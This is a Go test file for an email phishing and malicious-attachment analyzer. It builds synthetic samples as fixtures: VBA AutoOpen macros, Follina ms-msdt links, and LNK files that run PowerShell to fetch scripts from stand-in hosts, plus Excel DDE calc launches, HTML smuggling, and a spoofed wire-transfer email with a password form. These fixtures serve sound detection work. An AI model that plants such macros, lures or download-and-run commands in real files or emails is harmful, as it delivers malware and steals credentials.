package email

import (
	"archive/zip"
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"unicode/utf16"

	"guardian/collector/shared"
	"guardian/model"
)

// buildTestOLE2 constructs a valid v3 (512-byte sector) MS-CFB / OLE2 binary with arbitrary
// nested storages and streams (each stored in regular FAT sectors, >= 4096 cutoff bypassed by
// setting miniStreamCutoff=0 so every stream uses regular FAT chains cleanly).
type testOLEStream struct {
	path string
	data []byte
}

func buildTestOLE2(t *testing.T, streams []testOLEStream) []byte {
	t.Helper()

	type dirNode struct {
		name     string
		objType  byte
		data     []byte
		children []*dirNode
		id       int
		start    uint32
		size     uint32
	}
	root := &dirNode{name: "Root Entry", objType: ole2ObjRoot}
	findOrCreateStorage := func(parent *dirNode, name string) *dirNode {
		for _, c := range parent.children {
			if c.name == name && c.objType == ole2ObjStorage {
				return c
			}
		}
		n := &dirNode{name: name, objType: ole2ObjStorage}
		parent.children = append(parent.children, n)
		return n
	}
	for _, s := range streams {
		parts := strings.Split(strings.Trim(s.path, "/"), "/")
		cur := root
		for i := 0; i < len(parts)-1; i++ {
			cur = findOrCreateStorage(cur, parts[i])
		}
		cur.children = append(cur.children, &dirNode{
			name:    parts[len(parts)-1],
			objType: ole2ObjStream,
			data:    s.data,
			size:    uint32(len(s.data)),
		})
	}

	// Flatten directory nodes.
	var flat []*dirNode
	var collect func(n *dirNode)
	collect = func(n *dirNode) {
		n.id = len(flat)
		flat = append(flat, n)
		for _, c := range n.children {
			collect(c)
		}
	}
	collect(root)

	// Allocate sectors:
	// Sector 0..N-1: stream data
	// Next sectors: directory stream
	// Last sector(s): FAT
	var sectors [][]byte
	var fat []uint32
	allocChain := func(data []byte) uint32 {
		if len(data) == 0 {
			return ole2EndOfChain
		}
		start := uint32(len(sectors))
		for off := 0; off < len(data); off += 512 {
			sec := make([]byte, 512)
			copy(sec, data[off:min(off+512, len(data))])
			idx := uint32(len(sectors))
			sectors = append(sectors, sec)
			if off+512 < len(data) {
				fat = append(fat, idx+1)
			} else {
				fat = append(fat, ole2EndOfChain)
			}
		}
		return start
	}

	for _, n := range flat {
		if n.objType == ole2ObjStream {
			n.start = allocChain(n.data)
		} else {
			n.start = ole2EndOfChain
		}
	}

	// Build directory records (128 bytes each), linking siblings via RightID.
	dirBuf := make([]byte, ((len(flat)*128+511)/512)*512)
	writeDir := func(n *dirNode, rightID uint32) {
		rec := dirBuf[n.id*128 : (n.id+1)*128]
		u16 := utf16.Encode([]rune(n.name + "\x00"))
		for i, v := range u16 {
			if i*2+2 <= 64 {
				binary.LittleEndian.PutUint16(rec[i*2:i*2+2], v)
			}
		}
		binary.LittleEndian.PutUint16(rec[64:66], uint16(min(len(u16)*2, 64)))
		rec[66] = n.objType
		rec[67] = 1 // black
		binary.LittleEndian.PutUint32(rec[68:72], ole2NoStream)
		binary.LittleEndian.PutUint32(rec[72:76], rightID)
		childID := uint32(ole2NoStream)
		if len(n.children) > 0 {
			childID = uint32(n.children[0].id)
		}
		binary.LittleEndian.PutUint32(rec[76:80], childID)
		binary.LittleEndian.PutUint32(rec[116:120], n.start)
		binary.LittleEndian.PutUint32(rec[120:124], n.size)
	}
	writeDir(root, ole2NoStream)
	for _, n := range flat {
		for i, c := range n.children {
			next := uint32(ole2NoStream)
			if i+1 < len(n.children) {
				next = uint32(n.children[i+1].id)
			}
			writeDir(c, next)
		}
	}

	firstDirSect := allocChain(dirBuf)
	fatSect := uint32(len(sectors))
	fat = append(fat, ole2FatSect)
	fatBuf := make([]byte, 512)
	for i := 0; i < 128; i++ {
		val := uint32(ole2FreeSect)
		if i < len(fat) {
			val = fat[i]
		}
		binary.LittleEndian.PutUint32(fatBuf[i*4:i*4+4], val)
	}
	sectors = append(sectors, fatBuf)

	// Header (512 bytes)
	hdr := make([]byte, 512)
	copy(hdr[0:8], ole2Magic)
	binary.LittleEndian.PutUint16(hdr[24:26], 0x003E)
	binary.LittleEndian.PutUint16(hdr[26:28], 0x0003) // v3
	binary.LittleEndian.PutUint16(hdr[28:30], 0xFFFE) // little-endian
	binary.LittleEndian.PutUint16(hdr[30:32], 9)      // 512-byte sectors
	binary.LittleEndian.PutUint16(hdr[32:34], 6)      // 64-byte mini sectors
	binary.LittleEndian.PutUint32(hdr[44:48], 1)      // 1 FAT sector
	binary.LittleEndian.PutUint32(hdr[48:52], firstDirSect)
	binary.LittleEndian.PutUint32(hdr[56:60], 0) // miniStreamCutoff = 0 (all regular chains)
	binary.LittleEndian.PutUint32(hdr[60:64], ole2EndOfChain)
	binary.LittleEndian.PutUint32(hdr[64:68], 0)
	binary.LittleEndian.PutUint32(hdr[68:72], ole2EndOfChain)
	binary.LittleEndian.PutUint32(hdr[72:76], 0)
	for i := 0; i < 109; i++ {
		binary.LittleEndian.PutUint32(hdr[76+i*4:80+i*4], ole2FreeSect)
	}
	binary.LittleEndian.PutUint32(hdr[76:80], fatSect)

	var out bytes.Buffer
	out.Write(hdr)
	for _, s := range sectors {
		out.Write(s)
	}
	return out.Bytes()
}

// compressOVBAUncompressed wraps raw VBA source in a valid MS-OVBA compressed container
// using literal tokens so DecompressOVBA exercises the real compressed-chunk path.
func compressOVBALiteral(src []byte) []byte {
	var chunk bytes.Buffer
	for i := 0; i < len(src); i += 8 {
		chunk.WriteByte(0x00) // all 8 tokens are literals
		end := min(i+8, len(src))
		chunk.Write(src[i:end])
	}
	chunkBytes := chunk.Bytes()
	var out bytes.Buffer
	out.WriteByte(0x01) // signature
	hdr := uint16(0x8000 | 0x3000 | ((len(chunkBytes) - 1) & 0x0FFF))
	_ = binary.Write(&out, binary.LittleEndian, hdr)
	out.Write(chunkBytes)
	return out.Bytes()
}

func buildZipBytes(t *testing.T, files map[string][]byte, encrypt bool) []byte {
	t.Helper()
	var buf bytes.Buffer
	zw := zip.NewWriter(&buf)
	for name, content := range files {
		hdr := &zip.FileHeader{Name: name, Method: zip.Deflate}
		if encrypt {
			hdr.Flags |= 0x1
		}
		w, err := zw.CreateHeader(hdr)
		if err != nil {
			t.Fatal(err)
		}
		if _, err := w.Write(content); err != nil {
			t.Fatal(err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatal(err)
	}
	return buf.Bytes()
}

func utf16LEBytes(s string) []byte {
	u := utf16.Encode([]rune(s))
	b := make([]byte, len(u)*2)
	for i, v := range u {
		binary.LittleEndian.PutUint16(b[i*2:i*2+2], v)
	}
	return b
}

func TestCleanEmailProducesZeroFindings(t *testing.T) {
	cleanDocx := buildZipBytes(t, map[string][]byte{
		"word/document.xml":            []byte(`<w:document><w:body><w:p><w:r><w:t>Quarterly report</w:t></w:r></w:p></w:body></w:document>`),
		"word/_rels/document.xml.rels": []byte(`<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink" Target="https://corp.example.com/q4" TargetMode="External"/></Relationships>`),
	}, false)
	cleanPDF := []byte("%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF\n")

	eml := "From: Alice <alice@corp.example.com>\r\n" +
		"To: Bob <bob@corp.example.com>\r\n" +
		"Return-Path: <bounce@mail.corp.example.com>\r\n" +
		"Subject: =?UTF-8?B?UTQg5ZGo5oql5rGH5oC7?=\r\n" +
		"Date: Tue, 30 Dec 2026 10:00:00 +0800\r\n" +
		"Authentication-Results: mx.corp.example.com; spf=pass; dkim=pass; dmarc=pass\r\n" +
		"Received: from mail.corp.example.com (198.51.100.10) by mx.corp.example.com; Tue, 30 Dec 2026 10:00:00 +0800\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: multipart/mixed; boundary=\"B1\"\r\n\r\n" +
		"--B1\r\nContent-Type: text/html; charset=utf-8\r\n\r\n" +
		`<p>See <a href="https://corp.example.com/q4">https://corp.example.com/q4</a></p>` + "\r\n" +
		"--B1\r\nContent-Type: application/vnd.openxmlformats-officedocument.wordprocessingml.document\r\n" +
		"Content-Disposition: attachment; filename=\"report.docx\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
		base64.StdEncoding.EncodeToString(cleanDocx) + "\r\n" +
		"--B1\r\nContent-Type: application/pdf\r\n" +
		"Content-Disposition: attachment; filename=\"summary.pdf\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
		base64.StdEncoding.EncodeToString(cleanPDF) + "\r\n--B1--\r\n"

	res, err := AnalyzeEML("clean.eml", []byte(eml))
	if err != nil {
		t.Fatalf("AnalyzeEML clean failed: %v", err)
	}
	if res.RiskScore != 0 || res.RiskLevel != model.RiskInfo {
		t.Fatalf("clean email should have 0 score, got level=%s score=%d reasons=%v", res.RiskLevel, res.RiskScore, res.RiskReasons)
	}
	if res.Headers.Subject != "Q4 周报汇总" {
		t.Fatalf("RFC 2047 subject decode failed, got %q", res.Headers.Subject)
	}
	if res.Headers.SPF != "pass" || res.Headers.DKIM != "pass" || res.Headers.DMARC != "pass" {
		t.Fatalf("unexpected auth results: %+v", res.Headers)
	}
}

func TestSpoofedBECAndPhishingEML(t *testing.T) {
	eml := "From: \"ceo@corp.example.com\" <admin@evil-sender.xyz>\r\n" +
		"Reply-To: finance-urgent@gmail.com\r\n" +
		"Return-Path: <bounce@mailer.ru>\r\n" +
		"To: victim@corp.example.com\r\n" +
		"Subject: Urgent Wire Transfer\r\n" +
		"Date: Tue, 30 Dec 2026 11:00:00 +0800\r\n" +
		"Authentication-Results: mx.corp.example.com; spf=fail; dkim=fail; dmarc=fail\r\n" +
		"Received: from rogue.host (203.0.113.45) by mx.corp.example.com; Tue, 30 Dec 2026 11:00:00 +0800\r\n" +
		"MIME-Version: 1.0\r\n" +
		"Content-Type: text/html; charset=utf-8\r\n\r\n" +
		`<p>Verify at <a href="https://login-steal.xyz/auth">https://portal.corp.example.com/login</a></p>` +
		`<form action="https://login-steal.xyz/post"><input type="password" name="pw"></form>`

	res, err := AnalyzeEML("bec.eml", []byte(eml))
	if err != nil {
		t.Fatalf("AnalyzeEML BEC failed: %v", err)
	}
	if res.RiskLevel != model.RiskHigh {
		t.Fatalf("expected High risk, got %s (score=%d, reasons=%v)", res.RiskLevel, res.RiskScore, res.RiskReasons)
	}
	if len(res.Headers.OriginIPs) == 0 || res.Headers.OriginIPs[0] != "203.0.113.45" {
		t.Fatalf("expected origin IP 203.0.113.45, got %v", res.Headers.OriginIPs)
	}
	joined := strings.Join(res.RiskReasons, " | ")
	for _, want := range []string{"DMARC 校验失败", "SPF 校验失败", "显示名伪装", "Reply-To", "超链接伪装", "密码收集表单"} {
		if !strings.Contains(joined, want) {
			t.Errorf("expected reason containing %q, got %s", want, joined)
		}
	}
}

func TestEMLWithDocmVBAMacroAndFollina(t *testing.T) {
	vbaCode := []byte("Attribute VB_Name = \"Module1\"\r\nSub AutoOpen()\r\n  CreateObject(\"WScript.Shell\").Run \"powershell -enc AAAA http://198.51.100.77/p.ps1\"\r\nEnd Sub\r\n")
	vbaProj := buildTestOLE2(t, []testOLEStream{
		{path: "VBA/Module1", data: compressOVBALiteral(vbaCode)},
	})
	docm := buildZipBytes(t, map[string][]byte{
		"word/document.xml":            []byte(`<w:document><w:body><w:p>Enable Content</w:p></w:body></w:document>`),
		"word/vbaProject.bin":          vbaProj,
		"word/_rels/settings.xml.rels": []byte(`<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="ms-msdt:/id PCWDiagnostic /skip force" TargetMode="External"/></Relationships>`),
	}, false)

	eml := "From: hr@partner.example\r\nTo: user@corp.example\r\nSubject: Offer\r\n" +
		"MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"M1\"\r\n\r\n" +
		"--M1\r\nContent-Type: application/vnd.ms-word.document.macroEnabled.12\r\n" +
		"Content-Disposition: attachment; filename=\"offer.docm\"\r\nContent-Transfer-Encoding: base64\r\n\r\n" +
		base64.StdEncoding.EncodeToString(docm) + "\r\n--M1--\r\n"

	res, err := AnalyzeEML("macro.eml", []byte(eml))
	if err != nil {
		t.Fatalf("AnalyzeEML macro failed: %v", err)
	}
	if res.RiskLevel != model.RiskHigh {
		t.Fatalf("expected High risk, got %s (%d): %v", res.RiskLevel, res.RiskScore, res.RiskReasons)
	}
	joined := strings.Join(res.RiskReasons, " | ")
	for _, want := range []string{"AutoOpen", "WScript.Shell", "PowerShell", "ms-msdt", "http://198.51.100.77/p.ps1"} {
		if !strings.Contains(joined, want) {
			t.Errorf("expected %q in reasons, got: %s", want, joined)
		}
	}
}

func TestOutlookMSGWithWeaponizedLNK(t *testing.T) {
	// Build a minimal LNK binary carrying UTF-16LE powershell command.
	lnk := append([]byte{}, lnkMagic...)
	lnk = append(lnk, make([]byte, 64)...)
	lnk = append(lnk, utf16LEBytes("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -enc SQBFAFgA https://evil.example/a.ps1")...)

	msgBytes := buildTestOLE2(t, []testOLEStream{
		{path: "__substg1.0_007D001F", data: utf16LEBytes("From: billing@fake-bank.xyz\r\nAuthentication-Results: mx; spf=fail; dmarc=fail\r\nReceived: from bad.host (198.51.100.99) by mx\r\n")},
		{path: "__substg1.0_0037001F", data: utf16LEBytes("Invoice Overdue")},
		{path: "__substg1.0_1000001F", data: utf16LEBytes("Please open the attached invoice.")},
		{path: "__attach_version1.0_#00000000/__substg1.0_3707001F", data: utf16LEBytes("invoice.pdf.lnk")},
		{path: "__attach_version1.0_#00000000/__substg1.0_37010102", data: lnk},
	})

	res, err := AnalyzeMSG("sample.msg", msgBytes)
	if err != nil {
		t.Fatalf("AnalyzeMSG failed: %v", err)
	}
	if res.RiskLevel != model.RiskHigh {
		t.Fatalf("expected High risk for .msg, got %s (%d): %v", res.RiskLevel, res.RiskScore, res.RiskReasons)
	}
	if res.Headers.Subject != "Invoice Overdue" || res.Headers.DMARC != "fail" {
		t.Fatalf("unexpected msg headers: %+v", res.Headers)
	}
	joined := strings.Join(res.RiskReasons, " | ")
	for _, want := range []string{"双后缀伪装", "快捷方式(.lnk)", "powershell"} {
		if !strings.Contains(joined, want) {
			t.Errorf("expected %q in msg reasons, got: %s", want, joined)
		}
	}
}

func TestStandaloneAttachmentsAndEdgeCases(t *testing.T) {
	// 1. Legacy OLE2 .doc with Equation Native + VBA
	docBytes := buildTestOLE2(t, []testOLEStream{
		{path: "Equation Native", data: []byte{0x01, 0x02, 0x03}},
		{path: "Macros/VBA/ThisDocument", data: []byte("Attribute VB_Name = \"ThisDocument\"\nSub Document_Open()\n Shell(\"cmd.exe /c calc\")\nEnd Sub")},
	})
	docAtt := AnalyzeAttachment("resume.doc", "", docBytes, 0, "")
	if docAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("legacy .doc should be High, got %s: %v", docAtt.RiskLevel, docAtt.RiskReasons)
	}

	// 2. RTF exploit
	rtfAtt := AnalyzeAttachment("exploit.rtf", "", []byte(`{\rtf1{\object\objautlink{\*\objclass Equation.3}{\*\objdata 010500}}}`), 0, "")
	if rtfAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("RTF exploit should be High, got %s: %v", rtfAtt.RiskLevel, rtfAtt.RiskReasons)
	}

	// 3. PDF with OpenAction + JavaScript
	pdfAtt := AnalyzeAttachment("bill.pdf", "", []byte("%PDF-1.7\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >> endobj"), 0, "")
	if pdfAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("weaponized PDF should be High, got %s: %v", pdfAtt.RiskLevel, pdfAtt.RiskReasons)
	}

	// 4. HTML Smuggling
	htmlAtt := AnalyzeAttachment("statement.html", "text/html", []byte(`<script>var b=new Blob([Uint8Array.from(atob("TVqQ"),c=>c.charCodeAt(0))]);var u=URL.createObjectURL(b);</script><a download="inv.iso">dl</a>`), 0, "")
	if htmlAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("HTML smuggling should be High, got %s: %v", htmlAtt.RiskLevel, htmlAtt.RiskReasons)
	}

	// 5. Encrypted ZIP with double-extension executable
	encZip := buildZipBytes(t, map[string][]byte{"payment.pdf.exe": []byte("MZpayload")}, true)
	zipAtt := AnalyzeAttachment("docs.zip", "", encZip, 0, "")
	if zipAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("encrypted zip with .pdf.exe should be High, got %s: %v", zipAtt.RiskLevel, zipAtt.RiskReasons)
	}

	// 6. RLO filename + MZ magic masquerading as .pdf
	rloAtt := AnalyzeAttachment("invoice_\u202Efdp.exe", "", []byte("MZ\x90\x00"), 0, "")
	if rloAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("RLO filename should be High, got %s: %v", rloAtt.RiskLevel, rloAtt.RiskReasons)
	}
	mzPDF := AnalyzeAttachment("fake.pdf", "", []byte("MZ\x90\x00\x03\x00"), 0, "")
	if mzPDF.RiskLevel != model.RiskHigh {
		t.Fatalf("MZ-as-PDF should be High, got %s: %v", mzPDF.RiskLevel, mzPDF.RiskReasons)
	}
}

func TestCollectPhishingSourceStatusAndMbox(t *testing.T) {
	dir := t.TempDir()
	// Write an mbox with 1 clean + 1 phishing email.
	mbox := "From alice@corp.example Tue Dec 30 10:00:00 2026\n" +
		"From: alice@corp.example\nSubject: Hi\nAuthentication-Results: mx; spf=pass; dkim=pass; dmarc=pass\n\nHello\n" +
		"From evil@bad.xyz Tue Dec 30 11:00:00 2026\n" +
		"From: \"boss@corp.example\" <evil@bad.xyz>\nSubject: Pay now\nAuthentication-Results: mx; spf=fail; dmarc=fail\n\nUrgent\n"
	if err := os.WriteFile(filepath.Join(dir, "inbox.mbox"), []byte(mbox), 0o600); err != nil {
		t.Fatal(err)
	}
	// Write a corrupt .eml that fails parsing so SourceUnavailable is recorded.
	if err := os.WriteFile(filepath.Join(dir, "broken.eml"), []byte("not a valid email header without colon"), 0o600); err != nil {
		t.Fatal(err)
	}

	tracker := model.NewSourceTracker()
	var items []model.EventLogItem
	shared.WithSourceTracker(tracker, func() {
		items = CollectPhishing(dir, 0)
	})

	if len(items) != 2 || items[0].RiskLevel != model.RiskHigh || items[1].RiskLevel != model.RiskInfo {
		t.Fatalf("expected 1 High + 1 Info finding from mbox, got %+v", items)
	}
	var sawRead, sawBroken bool
	for _, s := range tracker.List() {
		if strings.HasSuffix(s.Source, "inbox.mbox") && s.Status == model.SourceRead {
			sawRead = true
		}
		if strings.HasSuffix(s.Source, "broken.eml") && s.Status == model.SourceUnavailable {
			sawBroken = true
		}
	}
	if !sawRead || !sawBroken {
		t.Fatalf("expected SourceRead for mbox and SourceUnavailable for broken.eml, got %+v", tracker.List())
	}

	// Non-existent path must record SourceNotFound, never silently look clean.
	t2 := model.NewSourceTracker()
	shared.WithSourceTracker(t2, func() {
		_ = CollectPhishing(filepath.Join(dir, "does-not-exist.eml"), 0)
	})
	if len(t2.List()) != 1 || t2.List()[0].Status != model.SourceNotFound {
		t.Fatalf("expected SourceNotFound for missing path, got %+v", t2.List())
	}
}

func TestARCAuthResultsAndStandaloneExeAndMboxIncomplete(t *testing.T) {
	// ARC-Authentication-Results canonical key lookup.
	arcEML := []byte("From: CEO <ceo@corp.com>\r\n" +
		"To: user@corp.com\r\n" +
		"Subject: ARC test\r\n" +
		"ARC-Authentication-Results: i=1; mx.corp.com; spf=fail; dkim=fail; dmarc=fail\r\n" +
		"\r\nHello\r\n")
	res, err := AnalyzeEML("arc.eml", arcEML)
	if err != nil {
		t.Fatalf("AnalyzeEML failed: %v", err)
	}
	if res.Headers.SPF != "fail" || res.Headers.DKIM != "fail" || res.Headers.DMARC != "fail" {
		t.Fatalf("expected ARC auth results parsed, got spf=%q dkim=%q dmarc=%q", res.Headers.SPF, res.Headers.DKIM, res.Headers.DMARC)
	}

	// Standalone .exe in directory must be scanned; partial mbox must report HitLimit.
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "dropper.exe"), []byte("MZ\x90\x00"), 0o600); err != nil {
		t.Fatal(err)
	}
	badMbox := "From a@b Mon Jan 1 00:00:00 2026\nFrom: a@b.com\nSubject: ok\n\nhi\n" +
		"From bad Mon Jan 1 00:00:00 2026\nnot-a-valid-header\n"
	if err := os.WriteFile(filepath.Join(dir, "partial.mbox"), []byte(badMbox), 0o600); err != nil {
		t.Fatal(err)
	}
	analyses, statuses, err := AnalyzePath(dir)
	if err != nil {
		t.Fatalf("AnalyzePath failed: %v", err)
	}
	var sawExe bool
	for _, a := range analyses {
		if strings.HasSuffix(a.SourcePath, "dropper.exe") && a.RiskScore > 0 {
			sawExe = true
		}
	}
	if !sawExe {
		t.Fatalf("expected standalone dropper.exe to be scanned in directory, analyses=%d", len(analyses))
	}
	var sawHitLimit bool
	for _, s := range statuses {
		if strings.HasSuffix(s.Source, "partial.mbox") && s.Status == model.SourceHitLimit {
			sawHitLimit = true
		}
	}
	if !sawHitLimit {
		t.Fatalf("expected HitLimit status for partial.mbox, got %+v", statuses)
	}
}

func TestMailingListNoFPAndRealPhishSignalsAndExcelDDE(t *testing.T) {
	// Legitimate mailing list / newsletter with different Return-Path and Reply-To must stay clean.
	listEML := []byte("From: 张三 <zhangsan@example-dev.cn>\r\n" +
		"Reply-To: dev@dubbo.apache.org\r\n" +
		"Return-Path: <dev-return-123@dubbo.apache.org>\r\n" +
		"List-Id: <dev.dubbo.apache.org>\r\n" +
		"Subject: =?UTF-8?B?5Y+R5biD5YWs5ZGK?=\r\n" +
		"Authentication-Results: mx; spf=pass; dkim=pass; dmarc=pass\r\n" +
		"\r\n正常中文社区邮件内容\r\n")
	listRes, err := AnalyzeEML("list.eml", listEML)
	if err != nil {
		t.Fatalf("AnalyzeEML list failed: %v", err)
	}
	if listRes.RiskScore != 0 {
		t.Fatalf("expected clean score for legitimate mailing list, got %d: %v", listRes.RiskScore, listRes.RiskReasons)
	}

	// Empty From address + Reply-To + homoglyph/variation-selector spoofing.
	spoofEML := []byte("From: \"Facebook\" <>\r\n" +
		"Reply-To: stolen@hotmail.com\r\n" +
		"Subject: Someone tried to log in\r\n" +
		"\r\nClick here\r\n")
	spoofRes, err := AnalyzeEML("spoof.eml", spoofEML)
	if err != nil {
		t.Fatalf("AnalyzeEML spoof failed: %v", err)
	}
	if spoofRes.RiskLevel != model.RiskHigh {
		t.Fatalf("expected High for empty From + Reply-To, got %s (%d): %v", spoofRes.RiskLevel, spoofRes.RiskScore, spoofRes.RiskReasons)
	}

	homoEML := []byte("From: \"[ L\u0395DG\u0395R ]\" <support@rule.se>\r\n" +
		"Subject: Notice\r\n" +
		"\r\nBody\r\n")
	homoRes, err := AnalyzeEML("homo.eml", homoEML)
	if err != nil {
		t.Fatalf("AnalyzeEML homo failed: %v", err)
	}
	if homoRes.RiskScore < 45 {
		t.Fatalf("expected homoglyph detection on From display name, got %d: %v", homoRes.RiskScore, homoRes.RiskReasons)
	}

	// Excel OOXML DDE externalLink1.xml.
	xlsx := buildZipBytes(t, map[string][]byte{
		"xl/externalLinks/externalLink1.xml": []byte(`<externalLink><ddeLink ddeService="cmd" ddeTopic="/c calc.exe"/></externalLink>`),
	}, false)
	xlsxAtt := AnalyzeAttachment("dde.xlsx", "", xlsx, 0, "")
	if xlsxAtt.RiskLevel != model.RiskHigh {
		t.Fatalf("expected High for Excel DDE externalLink, got %s (%d): %v", xlsxAtt.RiskLevel, xlsxAtt.RiskScore, xlsxAtt.RiskReasons)
	}
}
